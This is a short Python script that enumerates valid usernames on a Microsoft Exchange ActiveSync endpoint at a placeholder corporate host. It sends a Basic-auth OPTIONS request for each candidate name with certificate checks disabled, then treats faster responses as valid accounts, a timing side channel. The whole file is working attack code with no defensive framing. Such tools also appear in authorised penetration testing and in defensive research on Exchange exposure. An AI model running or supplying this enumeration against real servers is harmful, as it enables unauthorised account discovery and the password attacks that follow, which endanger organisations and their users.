import requests
from requests.auth import HTTPBasicAuth

def probe_users(usernames, pwd, baseline):
    target = "https://mail.corp.example/Microsoft-Server-ActiveSync"
    valid = []
    for username in usernames:
        resp = requests.options(target, auth=HTTPBasicAuth(username, pwd), verify=False)
        if resp.elapsed.total_seconds() < baseline:
            valid.append(username)
    return valid
